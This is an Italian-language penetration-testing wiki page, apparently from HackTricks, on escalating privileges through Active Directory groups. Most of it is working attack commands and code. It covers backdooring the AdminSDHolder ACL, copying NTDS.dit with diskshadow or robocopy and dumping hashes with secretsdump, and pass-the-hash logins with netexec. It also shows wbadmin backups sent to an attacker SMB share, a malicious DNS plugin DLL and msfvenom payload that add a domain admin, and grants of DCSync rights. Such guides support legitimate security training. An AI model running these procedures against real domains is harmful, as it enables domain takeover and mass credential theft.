# <span class="translation-source-anchor" id="privileged-groups"></span>Gruppi privilegiati

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Gruppi noti con privilegi di amministrazione

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Questo gruppo è autorizzato a creare account e gruppi che non sono amministratori del dominio. Inoltre, consente l'accesso locale al Domain Controller (DC).

Per identificare i membri di questo gruppo, viene eseguito il seguente comando:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

L'aggiunta di nuovi utenti è consentita, così come l'accesso locale al DC.<sup>[[1]](#references)</sup>

Un percorso condizionale dalla gestione degli account all'accesso come amministratore locale è un **gruppo ordinario delegato alla lettura della password LAPS di un computer**. Verifica i diritti effettivi di scrittura dell'appartenenza a quel gruppo specifico, se è protetto e se un account nuovo o controllato può effettivamente entrarvi. Aggiorna il token dell'account prima di testare l'autorizzazione di lettura LAPS sul computer di destinazione. Per Windows LAPS crittografato, l'autorizzazione di lettura nella directory e l'autorità di decrittazione della password sono requisiti distinti; l'appartenenza al gruppo o l'appartenenza a Account Operators, da sole, non garantiscono né l'una né l'altra. Vedi [l'ambito di Account Operators descritto da Microsoft](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) e [la delega di Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>Gruppo AdminSDHolder

La Lista di controllo degli accessi (ACL) del gruppo **AdminSDHolder** è fondamentale, poiché definisce le autorizzazioni per tutti i «gruppi protetti» all'interno di Active Directory, compresi i gruppi con privilegi elevati. Questo meccanismo garantisce la sicurezza di questi gruppi impedendo modifiche non autorizzate.

Un attaccante potrebbe sfruttare questa situazione modificando l'ACL del gruppo **AdminSDHolder** e concedendo autorizzazioni complete a un utente standard. In questo modo, quell'utente otterrebbe il pieno controllo su tutti i gruppi protetti. Se le autorizzazioni di questo utente vengono modificate o rimosse, verrebbero ripristinate automaticamente entro un'ora, in virtù della progettazione del sistema.<sup>[[14]](#references)</sup>

La documentazione recente di Windows Server considera ancora **protetti** diversi gruppi predefiniti di operatori (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins` e così via). Per impostazione predefinita, il processo **SDProp** viene eseguito sul **PDC Emulator** ogni 60 minuti, imposta `adminCount=1` e disabilita l'ereditarietà sugli oggetti protetti. Questo è utile sia per la persistenza sia per individuare utenti privilegiati obsoleti, rimossi da un gruppo protetto ma ancora associati all'ACL non ereditaria.<sup>[[12]](#references)</sup>

I comandi per esaminare i membri e modificare le autorizzazioni includono:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Uno script è disponibile per velocizzare il processo di ripristino: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Per ulteriori dettagli, visita [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>Cestino di AD

La visibilità degli oggetti eliminati è controllata dalle autorizzazioni effettive della directory; il solo nome di un gruppo non dimostra che l'identità corrente possa elencare o ripristinare un oggetto. Il Cestino di AD deve essere stato abilitato prima dell'eliminazione per consentire un ripristino completo; inoltre, per ripristinare un oggetto sono necessari anche i diritti Reanimate-Tombstones sulla radice del contesto dei nomi, i diritti di rinomina e CREATE_CHILD sul contenitore di destinazione. Le [indicazioni di Microsoft sul Cestino](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) e le [regole di autorizzazione per l'annullamento dell'eliminazione](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) distinguono queste condizioni. Un'identità autorizzata con accesso in lettura agli oggetti eliminati può esaminare i record, che potrebbero rivelare informazioni sensibili:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Questo è utile per **ricostruire i percorsi di privilegi precedenti**. Gli oggetti eliminati possono ancora esporre `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, SPN precedenti o il DN di un gruppo privilegiato eliminato che un altro operatore può ripristinare in seguito.

Gli attributi definiti dall’applicazione possono anche conservare materiale di credenziali precedente mentre un oggetto si trova nello stato eliminato. Consideralo come un indizio da verificare separatamente: l’identità corrente deve poter enumerare l’oggetto eliminato **e** leggere quell’attributo, il valore deve essere una credenziale utilizzabile e un principal ancora attivo deve accettarla. L’appartenenza a un gruppo o il solo nome di un account eliminato non dimostrano nessuno di questi passaggi; evita di stampare i valori delle credenziali durante l’enumerazione ordinaria. [La documentazione di Microsoft sul Cestino](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) descrive la conservazione degli attributi dopo l’eliminazione.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Rianimare un account eliminato tramite ACL delegate

Un risultato `WRITE` di uno strumento ACL relativo a un account eliminato è un indizio, non la prova che tutti i permessi di ripristino siano effettivi.<sup>[[18]](#references)</sup> Esamina direttamente l'ACL dell'oggetto eliminato e `lastKnownParent`; i percorsi di BloodHound potrebbero omettere le ACL degli oggetti eliminati.<sup>[[19]](#references)</sup> Un account ripristinato può conservare il proprio hash della password, ma il ripristino non rivela la password né concede diritti di reimpostazione della password. Per l'autenticazione è comunque necessaria una credenziale valida.<sup>[[19]](#references)</sup>

Per enumerare gli account eliminati nascosti e confermare il diritto di rianimazione da Linux, usa `bloodyAD` con i controlli LDAP per gli oggetti riciclati e i collegamenti disattivati. Quindi ripristina l'account scelto tramite il suo `sAMAccountName`. Sostituisci il dominio, l'host e l'identità di esempio con quelli dell'ambiente esaminato; verifica il DN di destinazione e `lastKnownParent` prima della scrittura.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Accesso al controller di dominio

L'accesso ai file sul DC è limitato, a meno che l'utente non faccia parte del gruppo `Server Operators`, il che modifica il livello di accesso.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Escalation dei privilegi

Con `PsService` o `sc` di Sysinternals è possibile esaminare e modificare le autorizzazioni dei servizi. Il gruppo `Server Operators`, ad esempio, ha il controllo completo su determinati servizi, consentendo l'esecuzione di comandi arbitrari e l'escalation dei privilegi:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Questo comando rivela che `Server Operators` dispone di accesso completo, consentendo la manipolazione dei servizi per ottenere privilegi elevati.

## Backup Operators

L'appartenenza a `Backup Operators` può concedere `SeBackupPrivilege` e `SeRestorePrivilege` su un host, a seconda dei criteri locali e della sessione di accesso. Controlla il **token effettivo del processo che esegue i comandi** con `whoami /groups` e `whoami /priv`: la sola appartenenza al gruppo non dimostra che `SeBackupPrivilege` sia presente e abilitato. Se il privilegio è presente ma disabilitato, potrebbe essere abilitato in quel token; se è assente o è stato rimosso, queste operazioni di backup non possono utilizzarlo. `SeBackupPrivilege` consente **letture** protette tramite API compatibili con il backup (ad esempio, `FILE_FLAG_BACKUP_SEMANTICS` o `robocopy /B`); `SeRestorePrivilege` è un privilegio distinto per le operazioni di ripristino/scrittura. Le normali visualizzazioni degli elenchi di directory e le copie non utilizzano necessariamente la semantica di backup.<sup>[[1]](#references)</sup>

Per elencare i membri del gruppo, esegui:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Attacco locale

Su un host in cui il token effettivo dispone di `SeBackupPrivilege`, la seguente copia consapevole dei backup può leggere un file protetto:

1. Importa le librerie necessarie:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Se il privilegio è presente ma disabilitato, abilitalo e verifica il suo stato in questo processo:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Copia un file da una directory ad accesso limitato, ad esempio:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>Attacco AD

`NTDS.dit` è il database di Active Directory su un **controller di dominio (DC)**. Questo percorso richiede un token adeguato sul DC e l’accesso al volume che contiene il database; l’appartenenza al gruppo Backup Operators altrove non concede l’accesso a un DC specifico. Un database attivo è normalmente bloccato, quindi prima di copiarlo usa una copia shadow accessibile o un’altra funzionalità di backup. Anche la creazione o l’esposizione di una copia shadow dipende dalla configurazione VSS dell’host e dai diritti del chiamante. L’esempio seguente presuppone che il DC archivi `NTDS.dit` su `C:` nel percorso `\Windows\NTDS`; se così non fosse, modifica il volume e il percorso.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Uso di diskshadow.exe

1. Se consentito, crea ed esponi una copia shadow dell’unità `C:` del DC come `F:`:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Copia `NTDS.dit` dalla copia shadow:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

In alternativa, usa `robocopy` per copiare i file:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Salva l'hive `SYSTEM` del DC per l'estrazione offline. `SAM` è il database degli account locali sui sistemi membri; l'hive `SAM` di un DC non sostituisce `NTDS.dit` né è una fonte dell'hash dell'amministratore del dominio:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Trasferisci `ntds.dit` e `SYSTEM.SAV` sull’host di analisi ed estrai gli hash degli account di dominio. Un hive `SAM` salvato da un sistema membro, insieme al corrispondente hive `SYSTEM`, restituisce invece gli hash degli account locali:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Se è stato recuperato da `NTDS.dit` un hash dell'**Amministratore di dominio**, è possibile verificarlo per l'autenticazione al dominio. Un hash dell'Amministratore locale proveniente da `SAM.SAV` è una credenziale diversa e non consente l'autenticazione come Amministratore di dominio.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Utilizzo di wbadmin.exe

1. Configura un file system NTFS per il server SMB sulla macchina dell’attaccante e memorizza nella cache le credenziali SMB sulla macchina bersaglio.
2. Usa `wbadmin.exe` per eseguire il backup del sistema e l’estrazione di `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Per una dimostrazione pratica, guarda [VIDEO DIMOSTRATIVO CON IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

I membri del gruppo **DnsAdmins** possono sfruttare i propri privilegi per caricare una DLL arbitraria con privilegi SYSTEM su un server DNS, spesso ospitato sui controller di dominio. Questa funzionalità offre un notevole potenziale di sfruttamento.

Per elencare i membri del gruppo DnsAdmins, usa:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Eseguire una DLL arbitraria (CVE‑2021‑40469)

> [!NOTE]
> Questa vulnerabilità consente l’esecuzione di codice arbitrario con privilegi SYSTEM nel servizio DNS (solitamente all’interno dei DC). Questo problema è stato risolto nel 2021.

I membri possono fare in modo che il server DNS carichi una DLL arbitraria (localmente o da una condivisione remota) usando comandi come:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

È necessario riavviare il servizio DNS (operazione che potrebbe richiedere autorizzazioni aggiuntive) affinché la DLL venga caricata:

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Per ulteriori dettagli su questo vettore di attacco, consulta ired.team.

#### Mimilib.dll

È inoltre possibile usare mimilib.dll per eseguire comandi, modificandola per eseguire comandi specifici o reverse shell. [Consulta questo post](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html) per maggiori informazioni.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>Record WPAD per MitM

I DnsAdmins possono manipolare i record DNS per effettuare attacchi Man-in-the-Middle (MitM) creando un record WPAD dopo aver disabilitato l’elenco globale di blocco delle query. Strumenti come Responder o Inveigh possono essere usati per lo spoofing e per acquisire il traffico di rete.

### Event Log Readers
I membri possono accedere ai registri eventi, trovandovi potenzialmente informazioni sensibili come password in testo semplice o dettagli sull’esecuzione di comandi:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## <span class="translation-source-anchor" id="exchange-windows-permissions"></span>Autorizzazioni di Exchange Windows

Questo gruppo può modificare le DACL sull’oggetto di dominio, concedendo potenzialmente privilegi DCSync. Le tecniche di escalation dei privilegi che sfruttano questo gruppo sono descritte nel repository GitHub Exchange-AD-Privesc.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Se puoi agire come membro di questo gruppo, l’abuso classico consiste nel concedere a un principal controllato da un aggressore i diritti di replica necessari per [DCSync](dcsync.md):

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Storicamente, **PrivExchange** concatenava l’accesso alle mailbox, forzava l’autenticazione di Exchange e inoltrava l’autenticazione LDAP per ottenere questa stessa capacità. Anche quando quel percorso di inoltro è mitigato, l’appartenenza diretta a `Exchange Windows Permissions` o il controllo di un server Exchange restano una via di grande valore per ottenere diritti di replica del dominio.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Amministratori Hyper-V

Gli amministratori Hyper-V hanno accesso completo a Hyper-V, che può essere sfruttato per ottenere il controllo dei Domain Controller virtualizzati. Ciò include la clonazione di DC attivi e l’estrazione degli hash NTLM dal file NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Esempio di sfruttamento

In genere, l’abuso pratico consiste nell’**accesso offline ai dischi o ai checkpoint dei DC**, piuttosto che nei vecchi trucchi LPE a livello di host. Con l’accesso all’host Hyper-V, un operatore può creare un checkpoint o esportare un Domain Controller virtualizzato, montare il VHDX ed estrarre `NTDS.dit`, `SYSTEM` e altri segreti senza interagire con LSASS all’interno della macchina guest:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Da lì, riutilizza il workflow di `Backup Operators` per copiare offline `Windows\NTDS\ntds.dit` e gli hive del registro. Workflow correlato per i file di backup:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Questo gruppo consente ai membri di creare Group Policy nel dominio. Tuttavia, i suoi membri non possono applicare le Group Policy a utenti o gruppi, né modificare le GPO esistenti.

La sfumatura importante è che il **creatore diventa proprietario della nuova GPO** e di solito ottiene diritti sufficienti per modificarla in seguito. Ciò rende interessante questo gruppo quando puoi:

- creare una GPO malevola e convincere un amministratore a collegarla a un'OU o a un dominio di destinazione
- modificare una GPO che hai creato e che è già collegata a una posizione utile
- abusare di un altro diritto delegato che consente di collegare GPO, mentre questo gruppo ti fornisce i permessi di modifica

In pratica, l'abuso consiste normalmente nell'aggiungere tramite i file di policy basati su SYSVOL una modifica di **Immediate Task**, **startup script**, **local admin membership** o **user rights assignment**.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Se modifichi manualmente il GPO tramite `SYSVOL`, ricorda che la modifica da sola non è sufficiente: è necessario aggiornare anche `versionNumber`, `GPT.ini` e, talvolta, `gPCMachineExtensionNames`, altrimenti i client ignoreranno l’aggiornamento dei criteri.<sup>[[9]](#references)</sup>

## Organization Management

Negli ambienti in cui è distribuito **Microsoft Exchange**, un gruppo speciale noto come **Organization Management** dispone di capacità significative. Questo gruppo è privilegiato e può **accedere alle caselle di posta di tutti gli utenti del dominio**; inoltre, mantiene il **controllo completo sull'unità organizzativa (OU) 'Microsoft Exchange Security Groups'**. Questo controllo include il gruppo **`Exchange Windows Permissions`**, che può essere sfruttato per l'escalation dei privilegi.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Sfruttamento dei privilegi e comandi

#### Print Operators

I membri del gruppo **Print Operators** dispongono di diversi privilegi, tra cui **`SeLoadDriverPrivilege`**, che consente loro di **accedere localmente a un Domain Controller**, arrestarlo e gestire le stampanti. Per sfruttare questi privilegi, soprattutto se **`SeLoadDriverPrivilege`** non è visibile in un contesto non elevato, è necessario aggirare User Account Control (UAC).<sup>[[1]](#references)</sup>

Per elencare i membri di questo gruppo, si usa il seguente comando PowerShell:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Sui Domain Controller questo gruppo è pericoloso perché i criteri predefiniti dei Domain Controller concedono **`SeLoadDriverPrivilege`** a `Print Operators`. Se ottieni un token con privilegi elevati per un membro di questo gruppo, puoi abilitare il privilegio e caricare un driver firmato ma vulnerabile per ottenere l’escalation a kernel/SYSTEM.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Per i dettagli sulla gestione dei token, consulta [Token di accesso](../windows-local-privilege-escalation/access-tokens.md).

#### Remote Desktop Users

Ai membri di questo gruppo viene concesso l’accesso ai PC tramite Remote Desktop Protocol (RDP). Per enumerare questi membri, sono disponibili comandi PowerShell:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Ulteriori approfondimenti sullo sfruttamento di RDP sono disponibili in risorse dedicate al penetration testing.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Utenti di gestione remota

I membri possono accedere ai PC tramite **Windows Remote Management (WinRM)**. L’enumerazione di questi membri si effettua tramite:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Per le tecniche di sfruttamento relative a **WinRM**, è necessario consultare documentazione specifica.

#### <span class="translation-source-anchor" id="server-operators"></span>Operatori server

Questo gruppo dispone delle autorizzazioni per eseguire varie configurazioni sui controller di dominio, inclusi i privilegi di backup e ripristino, la modifica dell'ora di sistema e l'arresto del sistema.<sup>[[1]](#references)</sup> Per enumerarne i membri, viene fornito il comando:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Sui Domain Controller, `Server Operators` ereditano comunemente diritti sufficienti per **riconfigurare o avviare/arrestare i servizi** e ricevono anche `SeBackupPrivilege`/`SeRestorePrivilege` tramite i criteri predefiniti dei DC. In pratica, questo li rende un ponte tra **l’abuso del controllo dei servizi** e **l’estrazione di NTDS**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Il fatto di non riuscire a elencare i servizi non esclude l'accesso a un **servizio noto**. Service Control Manager verifica `SC_MANAGER_ENUMERATE_SERVICE` per l'elencazione separatamente da `SC_MANAGER_CONNECT`; l'apertura di un servizio specifico verifica i relativi diritti, inclusi `SERVICE_CHANGE_CONFIG` e `SERVICE_START`. Esamina il token effettivo e l'ACL di quel servizio anche quando una query generica `sc.exe query` non riesce. I soli diritti di configurazione sono soltanto un indizio: l'identità del servizio, i diritti di avvio/arresto e un trigger utilizzabile determinano comunque se è possibile passare a un livello di privilegi superiore. Consulta il [riferimento di Microsoft sui diritti di accesso ai servizi](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Se l'ACL di un servizio concede a questo gruppo i diritti di modifica/avvio, imposta il servizio in modo che esegua un comando arbitrario, avvialo come `LocalSystem` e poi ripristina il `binPath` originale. Se il controllo dei servizi è bloccato, ricorri alle tecniche di `Backup Operators` descritte sopra per copiare `NTDS.dit`.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [ired.team – Account privilegiati e privilegi dei token](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Abuso di SeLoadDriverPrivilege per l'escalation dei privilegi](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Abuso dei permessi GPO](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – Abuso delle GPO, parte 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Guida per i red teamer alle GPO e alle OU](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Funzione ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — LDAP anonimo → password spray → SeBackupPrivilege → amministratore di dominio](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Appendice C: account e gruppi protetti in Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Come abusare di AdminSDHolder e installarvi una backdoor per ottenere persistenza come amministratore di dominio](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Abuso del privilegio DnsAdmins per l'escalation in Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Informazioni sull'abuso dell'edge GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Funzione NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Regole di autorizzazione per l'annullamento dell'eliminazione](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
